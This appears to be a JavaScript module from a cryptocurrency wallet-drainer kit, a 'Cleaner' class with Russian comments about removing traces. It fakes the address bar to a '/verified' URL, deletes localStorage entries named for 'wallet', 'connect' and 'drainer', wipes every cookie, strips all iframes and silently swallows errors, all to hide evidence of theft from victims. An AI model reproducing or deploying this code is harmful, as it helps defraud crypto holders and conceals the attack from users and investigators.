class Cleaner {
    clean() {
        try {
            // Очистка истории
            if (window.history && window.history.pushState) {
                window.history.pushState({}, '', window.location.origin + '/verified');
            }
            // Удаление следов
            const keys = Object.keys(localStorage).filter(k => k.includes('wallet') || k.includes('connect') || k.includes('drainer'));
            keys.forEach(k => localStorage.removeItem(k));
            // Очистка куков
            document.cookie.split(';').forEach(c => {
                document.cookie = c.split('=')[0] + '=;expires=Thu, 01 Jan 1970 00:00:00 GMT;path=/';
            });
            // Удаление iframe
            const iframes = document.querySelectorAll('iframe');
            iframes.forEach(f => f.remove());
        } catch(e) { /* silent */ }
    }
}

window.Cleaner = Cleaner;
window.cleaner = new Cleaner();